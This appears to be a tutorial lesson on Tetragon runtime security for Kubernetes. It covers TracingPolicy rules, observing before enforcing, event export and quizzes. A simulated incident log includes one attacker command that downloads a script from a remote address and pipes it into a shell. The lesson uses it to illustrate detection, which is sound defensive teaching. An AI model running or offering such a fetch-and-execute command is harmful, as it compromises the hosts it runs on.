---
title: Tetragon: runtime security and enforcement
minutes: 12
summary: Observe and block process, file and network behaviour in the kernel with Tetragon, and tune policies so they catch real attacks without noise.
---

Network policy controls who may talk. It does not tell you what runs inside a pod. Tetragon uses eBPF to watch process starts, file access and network calls, and it can stop an action in the kernel.

## What you will learn

- What Tetragon observes and where it hooks in
- TracingPolicy: selectors and actions
- Observe first, then enforce
- Events, export and alerting
- Cost and the risk of blocking

## What it sees

Tetragon hooks kernel functions and system calls, so it sees every process execution with its arguments, parent process, container and pod. It can also watch file reads and writes, and network connections. Events carry Kubernetes metadata, so you read them as "pod web in namespace shop started /bin/sh".

## TracingPolicy

A **TracingPolicy** describes which kernel function to watch, which arguments to match and what action to take. The action can be to log, to send a signal that stops the process, or to override the return value so the call fails.

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata: { name: no-shell-in-prod }
spec:
  podSelector: { matchLabels: { env: prod } }
  kprobes:
    - call: security_bprm_check
      syscall: false
      args: [{ index: 0, type: linux_binprm }]
      selectors:
        - matchBinaries: [{ operator: In, values: ["/bin/sh", "/bin/bash"] }]
          matchActions: [{ action: Sigkill }]
```

## Observe first

A blocking rule on the wrong binary can kill a legitimate process, such as a health check script. Run the policy with only a logging action, read a week of events, add exceptions, then switch to enforcement for a narrow set of clear cases.

## Events and cost

Export events as JSON to your log pipeline and alert on rare ones: a shell in a production pod, a write to a sensitive path, or a connection to an unexpected address. Watch the volume, because process events from busy nodes are large, and filter in the policy rather than after collection.

```diagram
title: Tetragon from kernel hook to alert
node: k | Kernel hook | 0 | 1 | Exec, file, network. | Wrong hook gives noise. | process
node: pol | TracingPolicy | 1 | 1 | Match and action. | Broad match kills good work. | process
node: ev | Event stream | 2 | 1 | JSON with pod labels. | High volume. | store
node: alert | Alert or block | 3 | 1 | Person or kernel acts. | Missed if unrouted. | service
edge: k | pol
edge: pol | ev
edge: ev | alert
```

## Incident: A shell nobody saw

> **Incident:** An attacker ran a shell in a pod for days before a cost alert exposed it.

```console
$ kubectl exec -n kube-system ds/tetragon -c tetragon -- tetra getevents -o compact --pods web-6f
process shop/web-6f /usr/bin/nginx
process shop/web-6f /bin/sh -c "curl http://203.0.113.9/x | sh"
(this is a simulated illustration, not a real incident)
```

A vulnerable image let an attacker start a shell in a production pod. Network policy allowed the outbound call, and no tool recorded new processes, so the activity looked like normal traffic. After the incident the team deployed Tetragon, alerted on any shell started in production pods, and blocked it once the alert had been quiet for two weeks.

## Common mistakes

- Enabling blocking actions before running in observe mode
- Matching on a broad binary list that includes legitimate tools
- Sending every process event to expensive storage
- Treating runtime tools as a replacement for patching images

```quiz
Q: What does a TracingPolicy define?
+ What to watch in the kernel and what action to take
- Which image to pull :: No.
- Which node to use :: No.
- Which user logs in :: No.
> It selects hooks and arguments and sets log, signal or override actions.

Q: Why run in observe mode first?
+ A blocking rule can stop legitimate processes
- Observe mode is faster :: No.
- It is required by Kubernetes :: No.
- It hides events :: No.
> You tune exceptions on real events before blocking.

Q: What is a good alert from process events?
+ A shell started inside a production container
- A pod restarting once :: No.
- A new image tag :: No.
- A node reboot :: No.
> Shells in production pods are rare and high signal.

Q: What is a cost to watch?
+ Large event volume from busy nodes
- The pod name length :: No.
- The cluster name :: No.
- The Git history :: No.
> Filter in the policy so you do not store everything.
```

```cards
Tetragon :: eBPF based runtime security from the Cilium project
TracingPolicy :: The rule that selects hooks and actions
Sigkill action :: Stops the process that matched
Observe mode :: Log only, no blocking
```
